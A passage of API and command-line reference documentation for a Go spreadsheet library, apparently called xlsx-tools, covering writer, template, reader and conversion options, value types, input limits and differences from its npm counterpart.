| `ColumnWidths` | none | The width of each column, from column A. A `Width` in `Columns` replaces the same entry. |
| `FreezeRows` | `0` | The number of top rows that stay on the screen when you scroll. Use the number of header rows. |
| `AutoFilter` | `false` | Adds filter buttons to the last header row. The filter covers all columns and all rows of the sheet. |
| `MaxRowHeight` | `409.5` | The maximum row height in points, from 15 to 409.5. `0` gives the default. |
| `AutoWidth` | `AutoWidthDefault` | `AutoWidthDefault`: the writer calculates the width of each column, unless you set fixed widths. `AutoWidthOff`: the writer calculates no width and holds back no rows. Fixed widths are still written. `AutoWidthOn` with fixed widths: the writer writes the fixed widths. It calculates the other columns. Another value is an error. |
| `MaxColumnWidth` | `50` | The largest calculated width, in characters, from 1 to 255. `0` gives 50. It does not change fixed widths. A value below 10 also sets the minimum width. Another value is an error. |
| `Protection` | `nil` | A `*SheetProtection`. Sheet protection is not security. It stops an accident. Each person can remove it, and each program can read the cells. To protect the content, use `Password`. See [Protect a sheet](#protect-a-sheet). |
| `ConditionalFormats` | none | A list of 1,000 rules at most: cell value rules, color scales and data bars. See [Conditional formats](#conditional-formats). |

For a new sheet, use `WithColumns`, `WithColumnWidths`, `WithFreezeRows`, `WithAutoFilter`, `WithMaxRowHeight`, `WithAutoWidth` and `WithMaxColumnWidth` in `AddSheet`. If you call `AddSheet` before the first row, the first sheet keeps the fields of `Options` that `AddSheet` does not set. `WithAutoFilter(false)` and `WithFreezeRows(0)` turn off the fields of `Options`.

#### Cell input

`WriteRows`, `WriteSeq` and `WriteHeaderRows` take `Row` values. A `Row` has `Cells`. Each `Cell` has these fields:

| Field | What it does |
|---|---|
| `Value` | The value of the cell. See [Values](#values). |
| `Type` | `TypeText`, `TypeNumber`, `TypeDate`, `TypeDateTime` or `TypeBoolean`. See [Numbers and dates](#numbers-and-dates). |
| `Colspan`, `Rowspan` | Merge cells. See [Merged cells](#merged-cells). |
| `Style` | A `Style`. The fields are `BackgroundColor`, `TextAlign`, `FontSize`, `FontWeight`, `Color`, `BorderColor`, `BorderStyle`, `NumberFormat`, `Wrap`, `VerticalAlign`, `Underline` and `Locked`. See [Styles](#styles). |
| `Formula` | A formula text. See [Formulas](#formulas). |
| `Link` | A link. See [Links](#links). |
| `List`, `ListFormula`, `ListLastRow` | A dropdown list. See [Dropdown lists](#dropdown-lists). |
| `Image` | A picture. See [Pictures](#pictures). |

`ObjectColumn` has `Key`, `Header`, `Type`, `Format`, `Style`, `List`, `ListFormula` and `ListLastRow`. See [Write objects](#write-objects).

#### `Convert(output, html, options)`

Converts all tables in an HTML string to one sheet. If the HTML has no table, `Convert` returns `ErrNoTable`. The full HTML string stays in memory. For large exports, use `NewWriter`.

**The HTML of the writer.** `Convert`, `WriteHeader`, `WriteChunk` and `WriteHTML` use the tokenizer and the table rules of the HTML reader. The references are the same as in [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text).

- A `<td>` or `<th>` after an unclosed inline element, such as `<td><b>a<td>b`, starts a new cell.
- A `<table>` after a closed row of a table, with no cell between them, is a sibling table. The writer writes its rows.
- A `<td>` or `<th>` outside a `<tr>` makes a row. This is also true in a fragment that has no `<table>`.
- The text of `<script>`, `<style>`, `<textarea>`, `<title>`, `<xmp>`, `<iframe>`, `<noembed>`, `<noframes>` and `<noscript>` elements is not cell text.
- Input that ends inside a comment, a declaration, one of these elements, a `<plaintext>` element or a quoted attribute value is an error. It is a `*ReadError` with `CodeBadXML`, and the message says `The HTML file ends inside`. Close the element or the comment, or remove the cut-off end of the input.
- A tag with more than 256 attributes gives a `*WorkbookLimitError`. Tables with more than 16 levels also give it. `WriteHTML` gives it for a tag of more than 1,048,576 bytes. An `img` tag can be longer: its limit is the base64 size of `MaxImageBytes` plus 1,048,576 bytes, so a `data:` image of the default 16 MiB limit works. A row of more than 16,384 cells gives the error of the column limit. The error comes when the 16,385th cell closes, not at the end of the row.
- A `<` at the end of the input is text.

#### HTML cell limit

The attributes `colspan` and `rowspan` can make many cells from a short text. `Options.MaxHTMLCells` and `TemplateWriterOptions.MaxHTMLCells` limit the cells that the writer makes from HTML. The default is 500,000,000.

- The limit applies to `Convert`, `WriteHeader`, `WriteChunk` and `WriteHTML`, also in a template writer. Rows from `WriteRows`, `WriteSeq`, `WriteValues` and `WriteObjects` do not count.
- The count includes the cells that `colspan` and `rowspan` cover and the empty cells that fill a short row. One counter serves all sheets.
- The writer checks a row before it makes the cells of a wide span.
- Past the limit, the error is a `*WorkbookLimitError` with the code `LIMIT`. The message names `MaxHTMLCells`.
- `Convert` makes each row as wide as the table. It does the check before it writes. The output gets no bytes, and `Convert` does not close it.
- A `Writer` or a `TemplateWriter` stops, as for each other error. An old file at the path of `CreateFile` does not change. An output with `CloseWithError` gets the error. Another output can keep a part of a file that does not open.

#### `Escape(text)`

Replaces `&`, `<`, `>`, `"` and `'` with HTML entities. Use it on each value that you put into the HTML.

#### `AddChart(cell, chart)`

`AddChart(cell string, chart Chart) error` puts a chart with a fixed size on the open sheet. The cell is the top left corner, for example `"F2"`.

| Field of `Chart` | Meaning |
|---|---|
| `Type` | `ChartColumn`, `ChartBar`, `ChartLine` or `ChartPie`. Required. |
| `Grouping` | `ChartClustered` (default) or `ChartStacked`. Only for `ChartColumn` and `ChartBar`. |
| `Width`, `Height` | The size in CSS pixels, from 1 to 65,535. 0 means the default, 480 by 288. |
| `OffsetX`, `OffsetY` | The distance from the top left corner of the cell, in pixels. 0 to 65,535. The offset stays inside the cell. |
| `DataSheet` | The sheet that holds the data, without regard to case. The default is the open sheet. |
| `Categories`, `CategoriesKey` | The category labels. Set one of them. They have the same forms as `Values` and `Key` of a series. |
| `Series` | The series. Each `ChartSeries` has `Values` or `Key`, and optional `Name` and `Color`. |
| `Title`, `XAxisTitle`, `YAxisTitle` | Texts of 255 characters at most (UTF-16 units). `XAxisTitle` is for the category axis. |
| `Legend` | `LegendRight` (default), `LegendBottom`, `LegendTop`, `LegendLeft` or `LegendNone`. |
| `DataLabels` | `LabelsValue` shows the values. `LabelsPercent` shows percentages, and is only for `ChartPie`. |
| `NumberFormat` | The number format of the value axis. A pie chart uses it for the labels. |
| `NoGridlines` | `true` removes the major gridlines of the value axis. |
| `NoMarkers` | `true` removes the markers of a `ChartLine` chart. |

#### `AddImage(source, cell, options...)`

Puts a picture with a fixed size at a cell of the open sheet. See [Pictures](#pictures).

| Item | What it does |
|---|---|
| `ImageBytes(data)`, `ImageFile(path)`, `ImageReader(reader)`, `ImageDataURI(uri)` | Make an `ImageSource`. |
| `Image(source)` | Makes the picture value for `Cell.Image` and for `WriteObjects`. |
| `.WithSize(width, height)`, `.WithAlt(text)` | Set the size in CSS pixels and the alt text of an `Image` value. A size of 0 means "not set". |
| `WithImageSize(width, height)`, `WithImageOffset(x, y)`, `WithImageAlt(text)` | The options of `AddImage`. The offset stays inside the cell. |

### Templates

See [Fill a template](#fill-a-template) for a guide.

#### `OpenTemplate`, `OpenTemplateReader` and `OpenTemplateStream`

| Function | Source |
|---|---|
| `OpenTemplate(path, options, open...)` | A file path. A `.xlsx` or `.xltx` file works. |
| `OpenTemplateReader(source, size, options, open...)` | An `io.ReaderAt` and its size. The reader must stay valid until `template.Close()`. |
| `OpenTemplateStream(source, options, open...)` | An `io.Reader`. The library copies it to a temporary file, with a limit of the source size plus 1 byte. `template.Close()` removes the file. The library also removes it on each error. |

Each function returns a `*Template` and an error. `OpenTemplate` reads and checks everything that it can before an output exists. A bad template fails here, and no output file exists. When the areas depend on `TemplateWriterOptions.Values`, the library cannot check the rows of the areas yet. It checks them in `NewWriter` or `CreateFile`.

`open...` is a list of `OpenOption` values:

| Option | Default | What it does |
|---|---|---|
| `WithMaxSourceBytes(n)` | 64 MiB | The largest source. A larger source fails with `CodeLimit`. |
| `WithMaxUncompressedBytes(n)` | 256 MiB | The most bytes that one pass over the template can inflate. Each fill has its own budget. |

`WithMaxCells`, `WithMaxTextBytes` and `WithMaxTextChars` do nothing for a template. The npm function `openTemplate` has no such options.

#### `TemplateOptions`

| Field | Default | What it does |
|---|---|---|
| `Sheet` | all sheets | Only this sheet can hold an area. A `{{key}}` cell on another sheet is a single value. |
| `Area` | the `{{key}}` row | `xlsx.TableArea("Sales")` or `xlsx.CellArea("Data", "A5")`. With this option, the one area has this place, and every other `{{key}}` cell is a single value. |
| `AllowActiveContent` | `false` | Copy external links, OLE objects, form controls, data connections, macro sheets, web extensions and external relationships (other than hyperlinks) as they are. Without it, a template with such a part fails with `TemplateActiveContent`. |

`TableArea(name)` returns a `TemplateAreaRef` for the first data row of a table. `CellArea(sheet, cell)` returns a `TemplateAreaRef` for the row of a cell. Write the values of a cell area by position.

#### `Template`

| Member | What it does |
|---|---|
| `Areas()` | A copy of the list of the areas that the markers decide, as `TemplateAreaInfo{Name, Sheet, Row, FirstColumn, LastColumn, Keys}`. It is empty when the areas depend on `Values`. |
| `Markers()` | A copy of the list of the `{{key}}` cells, as `TemplateMarkerInfo{Key, Area, Sheet, Cell}`. |
| `NewWriter(output, options)` | Makes a `*TemplateWriter` for an `io.Writer`. `Close` does not close the output. Close it yourself. |
| `CreateFile(path, options)` | Makes a `*TemplateWriter` for a file. The new file is at the path only after `Close`. See [The output file](#the-output-file). |
| `Close()` | Stops each open writer. An old output file does not change. It removes the temporary copy of a stream source. After `Close`, `NewWriter` and `CreateFile` return a `*ReadError` with `CodeClosed`. |

`NewWriter` and `CreateFile` check the plan of the areas at once. A plan error (`TemplateUnsupportedFeature`, `CodeLimit`, `TemplateNoArea`, `TemplateBadArea`) comes from `NewWriter` or `CreateFile`, and not from the first write. They also return `TemplateMissingValue`, `CodeClosed` for a closed template, an error for a negative `MaxRows`, and `CodeLimit` for more than 64 areas. A plan error leaves an existing file untouched. An error after the file starts (`TemplateUnknownKeys`, `TemplateNoKeys`, `TemplateAreaOrder`, the row limit or any write error) also leaves an existing file untouched.

#### `TemplateWriterOptions`

| Field | Default | What it does |
|---|---|---|
| `Values` | none | The single values, by key. A key that is in `Values` is a single value, also when its value is `nil`. |
| `MaxRows` | 1,048,576 | The most rows in a sheet. A higher number becomes 1,048,576. A negative number is an error. |
| `MaxHTMLCells` | 500,000,000 | The most cells that `WriteChunk` and `WriteHTML` make from HTML, in all areas. 0 means the default. See [HTML cell limit](#html-cell-limit). |
| `Async` | `false` | `true` compresses the sheet in a second goroutine. The file is the same. See [CPU time with 2 CPUs](#cpu-time-with-2-cpus). |
| `RichText` | `false` | `true`: HTML format tags make [rich text](#rich-text) in a cell. |
| `DetectNumbers` | `false` | A text cell that looks like a number becomes a number, as in `Options.DetectNumbers`. |
| `Location` | `time.UTC` | The time zone of a `time.Time` value. |
| `Logger` | none | A function that receives progress messages. |

#### `TemplateWriter`

| Method | What it does |
|---|---|
| `WriteRows(rows []Row)` | Writes rows into the only area. The cell at index `i` goes to column `FirstColumn + i`. An empty value, or `Text("")` with no formula and no link, keeps the cell of the template (its formula or constant). `Colspan`, `Rowspan` and `SkipRows` work. A row with `Header: true` is a `TemplateUnsupportedFeature` error. |
| `WriteValues(rows [][]Value)` | The same as `WriteRows` for rows of values, with no `Row` and `Cell` structures. |
| `WriteObjects(objects []map[string]any)` | Writes objects into the only area. A key goes to the columns of its marker or table column. A table area also accepts a key that differs only in upper and lower case, when exactly one column has that name. An exact name has priority. The library ignores a key that no column has. But an object with keys and no key of the area fails with `TemplateUnknownKeys`. |
| `WriteObjectSeq(objects iter.Seq[map[string]any])` | The same as `WriteObjects` for an iterator. |
| `WriteChunk(html string)` | Writes `<tr>` and `<td>` rows into the only area, by position. |
| `WriteHTML(input io.Reader)` | The same as `WriteChunk` for a reader. |
| `Area(name)` | Gives a `*TemplateAreaWriter` for one area. It returns `TemplateNoArea` for an unknown name. |
| `AreaNames()` | The names of the areas, in the order of the sheets. |
| `Close()` | Completes the file. Returns a `TemplateResult`. |
| `Abort(cause error)` | Stops the fill. An old output file does not change. See [Call the writer in the right way](#call-the-writer-in-the-right-way). |
| `RowCount()`, `RemainingRows()` | The rows of the sheet up to the last row that you wrote, and the rows that the sheet can still hold. Before the first write, they use the template. |

A `*TemplateAreaWriter` has the methods `WriteRows`, `WriteValues`, `WriteObjects`, `WriteObjectSeq`, `WriteChunk` and `WriteHTML`. They write into one area.

If a call fails, the writer aborts, and an old output file does not change. After `Close` or `Abort`, the write methods and `Close` fail with `CodeClosed`. `Abort` after `Close` does nothing.

#### `TemplateResult`

| Field | What it holds |
|---|---|
| `Rows` | The rows that you wrote into the first area. |
| `Sheet` | The sheet of the first area. |
| `FirstRow`, `LastRow` | The first and the last row of the first area in the output. |
| `MovedRows` | The number of rows of the template that moved down. |
| `Areas` | A `TemplateAreaResult{Name, Sheet, Rows, FirstRow, LastRow}` for each area. |

### Read options

| Option | Default | Meaning |
|---|---|---|
| `Sheet` | the first worksheet | `SheetByName(name)` or `SheetByIndex(index)`. An unknown sheet causes an error that lists the names. |
| `SerialDates` | `false` | With `true`, a number with a date format stays a number. |
| `Location` | `time.Local` | The time zone of a date. The same meaning as `Options.Location` of the writer, so write and read give the same time. |
| `BlankRows` | `false` | With `true`, rows that are not in the file come as rows without values, so `Number` has no gaps. HTML and tab-separated text have no gaps. |
| `NoTypes` | `false` | HTML tables and tab-separated text only. With `true`, each cell is text. The default gives numbers, `TRUE` and `FALSE`, and ISO dates. See [the rules](#read-html-tables-spreadsheetml-and-tab-separated-text). |
| `MaxSharedStringBytes` | 268,435,456 | The limit for the shared string table. See below. 0 gives the default. |
| `HeaderRow` | the first row with a value | `Objects` and `ReadObjects` only. The row number of the header. |
| `Formulas` | `false` | With `true`, a formula cell of an `.xlsx` or SpreadsheetML sheet gives a formula value with the formula text and the saved result. See [Read formulas](#read-formulas). |

The limits for the inflated bytes, for the size of the source, for the cell text and for the cell slots are not in `ReadOptions`. They apply to a whole workbook. Pass `WithMaxUncompressedBytes(limit)`, `WithMaxSourceBytes(limit)`, `WithMaxTextBytes(limit)` or `WithMaxCells(limit)` to `OpenWorkbook`, `OpenWorkbookReader` or `OpenWorkbookStream`. `ReadRows` and `ReadObjects` take them as last arguments. The limit for the inflated bytes is one budget of real inflated bytes for all zip entries of one open workbook. For an `.ods` file, the open counts the bytes of all sheets, and each `Rows` call counts the bytes of its sheet. It does not count the sheets that the reader skips to find a late sheet. For an `.xls` file, it counts the bytes that the reader reads from the compound file streams. For an HTML, SpreadsheetML or tab-separated file, it counts the bytes that the reader reads from the file, in all passes. It counts the real bytes, not the sizes in the zip headers, because the sender of a file controls those sizes. A zip entry with a header size above the remaining budget fails at once. Past the budget, the reader stops with `CodeLimit`. A budget of 0 is valid: it refuses every entry that has data. Without the option, there is no limit. Use it for files from users.

`WithMaxSourceBytes(limit)` limits the size of the source for every kind of source: a path, an `io.ReaderAt` and a stream. The copy of a stream to the temporary file stops at the limit, the reader removes the file and the error code is `CodeLimit`. Without the option, there is no limit. A stream source can fill the disk, so set the option on a server that reads files from users.

`WithMaxTextBytes(limit)` limits the total text that the workbook gives out. It counts the UTF-8 bytes of each text cell each time a row gives the cell out. A text cell is a shared string, inline text, the text of a formula or an error text. One counter serves all `Rows` calls of one open workbook, also from different goroutines. A shared string that many cells use counts for each cell. Past the limit, the reader stops with `CodeLimit` and a message that names `MaxTextBytes`. Without the option, the limit is 1,073,741,824 bytes (1 GiB). `math.MaxInt64` means no limit. Text in Japanese or Chinese uses three bytes for most characters, so it reaches the limit at approximately one third of the characters. `WithMaxUncompressedBytes` counts stream bytes only. It cannot stop a small file with 64,000 cells that point to one string of 32,767 characters. The reader gives out 2.1 billion characters of it. Set a lower `WithMaxTextBytes` value on a server that reads files from users.

`WithMaxTextChars(limit)` is the same limit in UTF-16 code units. This is the unit of the option `maxTextChars` of the npm package and of the command option `--max-text-chars`. It costs one scan of each text cell. `WithMaxTextBytes` costs one addition for each text cell. A text of only ASCII characters has the same size in both units. Use the last one of the two options that you pass.

`WithMaxCells(limit)` limits the cell slots that the workbook gives out, across all `Rows` calls. The default is 500,000,000. See [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text).

### Values

The writer and the reader use one `Value` type. Use `Kind()`, `AsText`, `AsNumber`, `AsBool`, `AsTime` and `AsFormula` to read it.

| Make a value | Kind | Read with | Excel cell |
|---|---|---|---|
| `Text(string)` | `ValueText` | `AsText` | Text. |
| `Number(float64)` | `ValueNumber` | `AsNumber` | A number. |
| `Int(int64)` up to 2^53 (9,007,199,254,740,992) | `ValueNumber` | `AsNumber` | A number. |
| `Int(int64)` past 2^53, or below -2^53 | `ValueText` | `AsText` | Text with all the digits, because an Excel number cannot hold them. Use `Number(float64(id))` for the nearest number. |
| `Bool(bool)` | `ValueBoolean` | `AsBool` | TRUE or FALSE. |
| `Date(time.Time)` | `ValueDate` | `AsTime` | A date. Excel shows it with the number format of the cell or the column. |
| `Empty()` | `ValueEmpty` | `Kind()` | An empty cell. The zero `Value` is also empty. |
| `RichText(runs...)` with `Run(text)` | `ValueRichText` | `AsText` | Text with formats in its parts. See [Rich text](#rich-text). |
| `Comment(text).On(value)` | `ValueComment` | `Kind()` | The cell of `value` with a note. See [Comments](#comments). |
| `Formula(text)` with `WithResult`, `WithArray` | `ValueFormula` | `AsFormula` | A live formula. See [Read formulas](#read-formulas). |
| `Link(url)` with `WithText`, `Image(source)` | | | A link or a picture, in `WriteObjects`. |

Do not compare an `Int` past 2^53 with `==`. It is not equal to a `Text` with the same digits. Compare the results of `AsText`.

What the reader gives for each cell:

| In the file | You get |
|---|---|
| Text (shared, inline or formula text) | `ValueText` |
| Number | `ValueNumber` |
| Number with a date or time format | `ValueDate` (a `time.Time`), or `ValueNumber` with `SerialDates` |
| `TRUE` or `FALSE` | `ValueBoolean` |
| Error such as `#DIV/0!` | `ValueText` with the error text |
| Formula | The result that the file saved. With `Formulas`, a `ValueFormula` value. See [Read formulas](#read-formulas). |
| Empty cell | `ValueEmpty` |
| SpreadsheetML `Number`, `String`, `Boolean`, `DateTime`, `Error` | A number (a date with a date style), text, a boolean, a date (`SerialDates` gives the serial number), text |
| HTML and tab-separated text | Text, or a typed value. See [the rules](#read-html-tables-spreadsheetml-and-tab-separated-text). |

A number with a duration format such as `[h]:mm` gives the number of days: 36 hours is `1.5`, so hours are the value times 24. A duration format has `[h]`, `[m]` or `[s]`, and no year or day. A time of day, such as `h:mm`, gives a `time.Time` on 1899-12-30. The 1904 date system works. The reader decodes `_x000D_` escapes and the 5 XML names and numeric references. It does not accept a DTD or custom entities. A text that is not valid UTF-8 gets the character U+FFFD for each bad sequence.

A `Text` value from a shared string points into the shared string table. If you keep it, you keep a chunk of approximately 64 KiB of the table. Copy the text with `strings.Clone` to avoid this.

### Conversion options

#### `XlsxToCSVOptions`

`XlsxToCSVOptions` embeds `ReadOptions` (`Sheet`, `SerialDates`, `Location`, `BlankRows`, `MaxSharedStringBytes`) and has these fields:

| Field | Default | Meaning |
|---|---|---|
| `Delimiter` | `,` | One character. It cannot be `"`, CR or LF. |
| `EOL` | `"\r\n"` | `"\r\n"` (RFC 4180) or `"\n"`. |
| `BOM` | `false` | `true` writes the UTF-8 byte order mark, so that Excel opens the file as UTF-8. |
| `EscapeFormulas` | `false` | `true` puts a `'` before a text that starts with `=`, `+`, `-`, `@`, a tab or a CR. |
| `MaxOutputBytes` | 4 GiB | The most bytes of output. 0 means the default and `math.MaxInt64` means no limit. |

#### `CSVWriterOptions`

| Field | Default | Meaning |
|---|---|---|
| `Delimiter` | `,` | One character. It cannot be `"`, CR or LF. |
| `EOL` | `"\r\n"` | `"\r\n"` (RFC 4180) or `"\n"`. |
| `NoBOM` | `false` | The writer writes the UTF-8 byte order mark first, so that Excel opens the file as UTF-8. `true` writes no byte order mark. |
| `NoEscapeFormulas` | `false` | The writer puts a `'` before a text that starts with `=`, `+`, `-`, `@`, a tab or a CR. `true` writes the text as it is. |
| `Location` | `time.Local` | The time zone of the date and the time of a `time.Time` value. |

The two fields with `No` in the name are on by default, because the zero value of a `bool` is `false`. This is the same pattern as `NoHeader` and `NoTypes`. Compare `XlsxToCSVOptions`: its `BOM` and `EscapeFormulas` are off by default.

#### `XlsxToJSONOptions`

`XlsxToJSONOptions` embeds `ReadOptions` and has these fields:

| Field | Default | Meaning |
|---|---|---|
| `Format` | `FormatJSON` | `FormatJSON` is one array of objects, written as `[\n{...},\n{...}\n]`. `FormatNDJSON` is one object on each line. |
| `Rows` | `RowsAsObjects` | `RowsAsObjects` uses the header row for the keys. `RowsAsArrays` writes the values of each row as an array. |
| `HeaderRow` (in `ReadOptions`) | the first row with a value | The row number of the header row. |
| `MaxOutputBytes` | 4 GiB | The most bytes of output. 0 means the default and `math.MaxInt64` means no limit. |

#### `CSVToXlsxOptions`

`CSVToXlsxOptions` has the field `Writer` (the writer `Options`: `SheetName`, `ColumnWidths`, `FreezeRows`, `MaxRows`, `Location`, and so on). `Writer.DetectNumbers` is not used, because `NoTypes` sets it. The other fields are:

| Field | Default | Meaning |
|---|---|---|
| `Delimiter` | `"auto"` | One character, or `"auto"`. `"auto"` counts `,`, `;`, tab and `\|` outside quotes in the first line (65,536 characters at most) and takes the most frequent. With no match, it uses a comma. |
| `Encoding` | `"utf8"` | The labels of the [Text encodings](#text-encodings) table, in any case, for example `"shift_jis"`, `"gb2312"`, `"euc-kr"`, `"windows-1251"`, `"iso-8859-2"`, `"koi8-r"`, `"latin1"` (windows-1252) and `"utf16le"`. A UTF-8, UTF-16LE or UTF-16BE byte order mark wins over this field, and the parser removes it. A label that the function does not know is a `*ConvertError` with the code `ConvertBadOption`. An empty string gives UTF-8. |
| `NoHeader` | `false` | By default, the first record is the header row. It is bold and frozen (`FreezeRows: 1`, unless you set `Writer.FreezeRows`). |
| `NoTypes` | `false` | By default, numbers, dates and `TRUE` and `FALSE` get types. With `true`, all cells are text. |
| `SheetOverflow` | `OverflowError` | `OverflowError` returns `*SheetRowLimitError` when a sheet is full. `OverflowNewSheet` continues on `Sheet1 (2)`, `Sheet1 (3)` and so on, and repeats the header row. |
| `KeepEmptyLines` | `false` | By default, lines without any character are not rows. `""` is not an empty line. |
| `MaxCells` | 500,000,000 | The most cells that the function writes. 0 means the default and `math.MaxInt64` means no limit. |

#### `JSONToXlsxOptions`

`JSONToXlsxOptions` has the field `Writer` and these fields:

| Field | Default | Meaning |
|---|---|---|
| `Format` | `FormatAuto` | `FormatArray` (`[{...},{...}]`), `FormatNDJSON`, or `FormatAuto`: a first byte `[` means an array. |
| `ObjectColumns` | the keys of the first object | The columns: `Key`, `Header`, `Type`, `Format`, `Style`, `List`, `ListFormula`, `ListLastRow`. |
| `ExtraKeys` | `ExtraKeysError` | What to do with a key that the first object does not have. See below. |
| `Types` | `false` | JSON has its own types, so a string stays text. With `true`, a number in a string becomes a number (`007` stays text), and a column whose first value looks like a date gets the date type. |
| `MaxRecordBytes` | 16,777,216 | The most bytes of one object. 0 gives the default. The least value is 2. |
| `MaxCells` | 500,000,000 | The most cells that the function writes. 0 means the default and `math.MaxInt64` means no limit. |
| `SheetOverflow` | `OverflowError` | The same as for CSV. |

#### `XlsToXlsxOptions`

`XlsToXlsxOptions` embeds `ReadOptions` (`Sheet`, `SerialDates`, `Location`, `MaxSharedStringBytes`) and has these fields:

| Field | Default | Meaning |
|---|---|---|
| `Writer` | none | The `Options` of the writer, for example `SheetName`, `MaxRows` and `ColumnWidths`. `DetectNumbers` has no effect. |
| `NoHeader` | `false` | By default, the first row is the header row. It is bold, and it stays on the screen when you scroll. |
| `SheetOverflow` | `OverflowError` | `OverflowNewSheet` continues on a new sheet and repeats the header row. |
| `Open` | none | `WithMaxUncompressedBytes`, `WithMaxSourceBytes`, `WithMaxTextBytes`, `WithMaxCells` and `WithEncoding`. |

### Command line options

| Option | Meaning |
|---|---|
| `--from <format>`, `--to <format>` | `xlsx`, `xls`, `html`, `xml`, `spreadsheetml` (these four are input only and all mean a workbook file), `csv`, `tsv`, `json` or `ndjson`. They replace the extension. |
| `--password-file <file>` | The first line of the file is the password of an `.xlsx` or `.xls` input, for `convert` and `sheets`. The file has 4,096 bytes at most. |
| `--output-password-file <file>` | The first line of the file is the password of the .xlsx output of `convert`. The file has 4,096 bytes at most. |
| `--sheet <name or index>` | The sheet to read. The default is the first worksheet. A value of only digits is the name of a sheet that has this name, and an index when there is none. For .xlsx output, it is the name of the sheet. |
| `--delimiter <character>` | Also `tab`, `comma`, `semicolon`, `pipe`, and `auto` for CSV input. |
| `--bom`, `--eol <lf\|crlf>`, `--escape-formulas` | CSV output. |
| `--format <json\|ndjson>`, `--arrays`, `--header-row <number>` | JSON output. |
| `--no-header`, `--no-types` | CSV input. `--no-types` also gives text for the cells of an HTML table or tab-separated file. |
| `--encoding <label>` | The text encoding of the input. It takes the labels of the [Text encodings](#text-encodings) table. It applies to CSV input and to HTML, SpreadsheetML and tab-separated input. A byte order mark wins. A label that the tool does not know is a usage error with the exit code 2. |
| `--no-auto-width` | .xlsx output: calculate no column width and hold back no rows. |
| `--max-column-width <n>` | .xlsx output: the largest calculated width, from 1 to 255. The default is 50. |
| `--types`, `--extra-keys <error\|ignore>` | JSON input. |
| `--utc`, `--serial-dates` | Dates in UTC. The serial number of a date cell. |
| `--sheet-overflow <error\|new-sheet>` | .xlsx output with a full sheet. |
| `--max-uncompressed-bytes <number>` | The limit for the bytes that the reader inflates (.xlsx, .ods) or reads from the streams (.xls) or from the file (HTML, SpreadsheetML, tab-separated text). Use it for files from users. |
| `--max-source-bytes <number>` | The largest input in bytes. It stops a huge file or a huge stream on standard input. Use it for files from users. |
| `--max-text-chars <number>` | The limit for the total text that the reader gives out, in UTF-16 characters, as in the npm package. It uses `WithMaxTextChars`. Without it, the limit is 1 GiB of UTF-8 bytes. |
| `--max-cells <number>` | The limit for the cell slots that the reader gives out (`WithMaxCells`). For CSV or JSON input, the limit for the cells that the tool writes (`MaxCells`), 1 or more. The default is 500,000,000. |
| `--max-output-bytes <number>` | The most bytes of CSV or JSON output, 1 or more. The default is 4 GiB. |

Each of these five limit options also takes the value `none`, for no limit.

**Files with a password.** For the input, use `--password-file <file>` or the variable `XLSX_TOOLS_PASSWORD`. For the .xlsx output of `convert`, use `--output-password-file <file>` or the variable `XLSX_TOOLS_OUTPUT_PASSWORD`. An option wins over its variable. A variable that is set and empty is an error for the output. There is no `--password` or `--output-password` option, because other users of the computer can see the arguments of a process. An output to CSV or JSON has no password.

Exit codes: 0 done, 1 conversion error, 2 usage error. The command prints the message and the code to standard error, for example `xlsx-tools: error: ... [BAD_CSV]`. It prints no stack trace. When the reader of standard output closes early (`| head`), the command stops and exits with 0. The command ignores SIGPIPE for this purpose.

### Differences from the npm package

The two libraries write the same sheet XML and read the same rows. These parts differ.

| Part | Go | npm |
|---|---|---|
| Cell values | One `Value` type with kinds and the functions `Text`, `Number`, `Int`, `Bool`, `Date`, `Empty`. | JavaScript values: `string`, `number`, `boolean`, `Date`, `null`. |
| Rows from an iterator | `WriteSeq` takes an `iter.Seq[Row]`. | `writeRows` takes an array. |
| Text limit of the reader | `WithMaxTextBytes` counts UTF-8 bytes, also for the default of 1 GiB. `WithMaxTextChars` counts UTF-16 units, as in npm. | `maxTextChars` counts UTF-16 units. |
| No limit | `math.MaxInt64` | `Infinity` |
| A limit of 0 in a struct field | `MaxOutputBytes`, `MaxCells` and `MaxHTMLCells` use the default for 0. | An option that is not set uses the default. |
| Reader limits of the text formats | The units are bytes. | The units are characters. |
| Keys of objects | Without `Columns`, the keys of the first object are in alphabetical order. | The keys keep their order. |
| Keys of an object or a map inside a value | The JSON text has the keys of a map in alphabetical order. | The keys keep their order. |
| A date or a number that is not finite, inside a nested value | A date has the RFC 3339 form of Go. `NaN` and infinity cause an error. | A date has the form of `toISOString()`. `NaN` and infinity become `null`. |
| An empty `Delimiter` or `EOL` | The default. | A `BAD_OPTION` error. |
| A style without a setting, in a row with `Sparse` | `Style{}` is no style, so an empty cell is not in the file. | `style: {}` writes an empty cell with a style. |
| The date 0001-01-01 00:00 UTC in an `.xlsx` cell | It is the zero `time.Time`, so the cell is empty. | The text of the date. |
| A lone UTF-16 surrogate from the `_xD800_` form in a text | U+FFFD. | JavaScript keeps it. |
| A lone UTF-16 surrogate in an `.xls` string | U+FFFD. | JavaScript keeps it. |
| A lone UTF-16 surrogate in UTF-16 CSV input | U+FFFD. | JavaScript keeps it, and the XML writer removes it. |
| Row queue | None. The reader gives each row to your loop at once. | A queue with a pause at 1,048,576 cell slots. |
| Output file of a conversion | `LazyFile` opens the file at the first byte. | The functions open the output at the first row. |
| End of the writer | `Abort(cause)` calls `CloseWithError` on the output when it has this method. | `abort(error)` destroys the stream. |
| CSV writer | `NewCSVWriter` and `CreateCSVFile`. `WriteRow` and `WriteRows` take `[]Value`. The line end is `EOL`. The byte order mark and the formula escape are on by default, so the options are `NoBOM` and `NoEscapeFormulas`. The time zone is `Location`. | `createCsvWriter`. `addRow` and `addRows`. The options are `lineEnding`, `bom`, `escapeFormulas` and `dateTimeZone`. |
| Goroutines | One call at a time for each writer. `Abort` is safe from any goroutine. | Not applicable. |
| Template writer | `NewWriter` and `CreateFile` of the template. `Close` gives the result. A plan error comes from `NewWriter` or `CreateFile`. The default `Location` is UTC. `Abort` is safe from any goroutine. | `createWriter`. `end()` gives the result. The first write gives a plan error. The default `dateTimeZone` is `local`. |
| Keys in `UNKNOWN_KEYS` | `TemplateUnknownKeys` lists the keys of the object in sorted order. | The keys keep their order. |
| Single values | A key that is in `Values` is a single value, also when its value is `nil`. | A key with the value `undefined` is an area key. |
| Shared formula index in a template | The library refuses an index above 2,147,483,647. | The library accepts the index. |
